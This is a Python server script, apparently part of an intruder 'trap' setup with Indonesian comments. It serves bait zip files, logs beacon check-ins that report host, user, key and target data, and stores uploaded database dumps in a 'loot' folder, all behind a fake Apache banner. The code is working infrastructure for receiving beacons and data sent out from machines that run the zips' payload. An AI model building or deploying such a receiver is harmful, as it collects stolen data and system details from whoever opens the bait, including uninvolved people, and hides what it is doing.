#!/usr/bin/env python3
"""Beacon receiver + mini file server (hanya zip, tanpa listing).

    python3 traps/beacon_server.py --port 8080 --dir traps/dist

Yang dilayani cuma tiga hal:
    GET /<nama>.zip   -> file zip di --dir
    GET /beacon?h=..&u=..&k=..[&n=..&d=..&t=..]  -> catat ke log, balas "ok"
    POST /upload?h=..&u=..&k=..&n=<nama>  -> simpan body (dump DB) ke --loot, balas "ok"
    lainnya           -> 404

Log sekarang di luar folder yang disajikan (default traps/beacon.log), jadi
beacon.log / file pendukung lain tidak ikut bisa diunduh penyerang.
"""
import argparse, http.server, os, re, time, urllib.parse

ZIPDIR = "."
LOGFILE = "beacon.log"
LOOTDIR = "loot"
MAX_UPLOAD = 8 * 1024 * 1024

PAGE_404 = b"<!DOCTYPE html>\n<html><head><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>\n"

# rate limit /beacon: maks WIN_MAX request per IP dalam WIN_SEC detik
WIN_SEC, WIN_MAX = 60, 5
HITS = {}


def allow(ip):
    now = time.time()
    ts = [t for t in HITS.get(ip, []) if now - t < WIN_SEC]
    if len(ts) >= WIN_MAX:
        HITS[ip] = ts
        return False
    ts.append(now)
    HITS[ip] = ts
    return True


class H(http.server.BaseHTTPRequestHandler):
    server_version = "Apache/2.4.68 (Debian)"
    sys_version = ""

    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        if u.path != "/upload":
            self.send_response(404); self.send_header("Content-Length", "0"); self.end_headers()
            return
        q = urllib.parse.parse_qs(u.query)

        def clean(val, pattern, default):
            s = re.sub(pattern, "", val)[:64]
            return s or default

        host = clean(q.get("h", ["?"])[0], r"[^A-Za-z0-9_.\-]", "?")
        user = clean(q.get("u", ["?"])[0], r"[^A-Za-z0-9_.\-]", "?")
        key = clean(q.get("k", ["-"])[0], r"[^0-9a-fA-F]", "-")[:32]
        name = clean(q.get("n", ["dump.sql"])[0], r"[^A-Za-z0-9_.\-]", "dump")[:64]
        if len(key) != 32:
            self.send_response(400); self.send_header("Content-Length", "0"); self.end_headers()
            return
        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        if length <= 0 or length > MAX_UPLOAD:
            self.send_response(413); self.send_header("Content-Length", "0"); self.end_headers()
            return
        data = self.rfile.read(length)
        try:
            os.makedirs(LOOTDIR, exist_ok=True)
            fn = "%s_%s_%s" % (time.strftime("%Y%m%d-%H%M%S"), host, name)
            fn = re.sub(r"[^A-Za-z0-9_.\-]", "_", fn)[:120]
            with open(os.path.join(LOOTDIR, fn), "wb") as f:
                f.write(data)
            line = "%s  [UPLOAD] host=%s user=%s key=%s ip=%s file=%s bytes=%d" % (
                time.strftime("%Y-%m-%d %H:%M:%S"), host, user, key, self.client_address[0], fn, len(data))
            with open(LOGFILE, "a") as f:
                f.write(line + "\n")
            print(line, flush=True)
        except OSError:
            pass
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    def do_HEAD(self):
        self.path = self.path
        name = os.path.basename(urllib.parse.urlparse(self.path).path)
        ok = name.endswith('.zip') and os.path.isfile(os.path.join(ZIPDIR, name))
        self.send_response(200 if ok else 404)
        self.send_header('Content-Type', 'application/zip' if ok else 'text/html')
        self.end_headers()

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        if u.path == "/beacon":
            ip = self.client_address[0]
            if not allow(ip):
                self.send_response(429)
                self.send_header("Retry-After", "30")
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            q = urllib.parse.parse_qs(u.query)

            def clean(val, pattern, default):
                s = re.sub(pattern, "", val)[:64]
                return s or default

            host = clean(q.get("h", ["?"])[0], r"[^A-Za-z0-9_.\-]", "?")
            user = clean(q.get("u", ["?"])[0], r"[^A-Za-z0-9_.\-]", "?")
            key = clean(q.get("k", ["-"])[0], r"[^0-9a-fA-F]", "-")[:32]
            if len(key) != 32:                  # payload asli selalu kirim 32 hex
                self.send_response(400)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", "11")
                self.end_headers()
                self.wfile.write(b"bad request")
                return
            line = "%s  host=%s user=%s key=%s ip=%s" % (
                time.strftime("%Y-%m-%d %H:%M:%S"), host, user, key, ip)
            nf = clean(q.get("n", ["-"])[0], r"[^0-9]", "-")[:6]
            nd = clean(q.get("d", ["-"])[0], r"[^0-9]", "-")[:6]
            tg = clean(q.get("t", ["-"])[0], r"[^A-Za-z0-9_.:/,\-]", "-")[:180]
            line += "  files=%s dumps=%s target=%s" % (nf, nd, tg)
            try:                                    # batasi ukuran log (anti disk-fill)
                if os.path.getsize(LOGFILE) > 512 * 1024:
                    keep = open(LOGFILE, errors="ignore").read().splitlines()[-500:]
                    open(LOGFILE, "w").write("\n".join(keep) + "\n")
            except OSError:
                pass
            with open(LOGFILE, "a") as f:
                f.write(line + "\n")
            print("[BEACON]", line, flush=True)
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", "2")
            self.end_headers()
            self.wfile.write(b"ok")
            return

        name = os.path.basename(u.path)
        if u.path.startswith("/") and name.endswith(".zip") and "/" not in u.path[1:].replace(name, ""):
            path = os.path.join(ZIPDIR, name)
            if os.path.isfile(path):
                data = open(path, "rb").read()
                self.send_response(200)
                self.send_header("Content-Type", "application/zip")
                self.send_header("Content-Length", str(len(data)))
                self.send_header("Content-Disposition", 'attachment; filename="%s"' % name)
                self.send_header("Last-Modified", time.strftime("%a, %d %b %Y %H:%M:%S GMT", time.gmtime(os.path.getmtime(path))))
                self.end_headers()
                self.wfile.write(data)
                return

        self.send_response(404)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(PAGE_404)))
        self.end_headers()
        self.wfile.write(PAGE_404)

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--dir", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "dist"))
    ap.add_argument("--log", default=None)
    ap.add_argument("--loot", default=None)
    a = ap.parse_args()
    ZIPDIR = a.dir
    LOGFILE = a.log or os.path.join(os.path.dirname(os.path.abspath(__file__)), "beacon.log")
    LOOTDIR = a.loot or os.path.join(os.path.dirname(os.path.abspath(__file__)), "loot")
    print("beacon_server on 0.0.0.0:%d  dir=%s  log=%s" % (a.port, ZIPDIR, LOGFILE))
    http.server.ThreadingHTTPServer(("0.0.0.0", a.port), H).serve_forever()
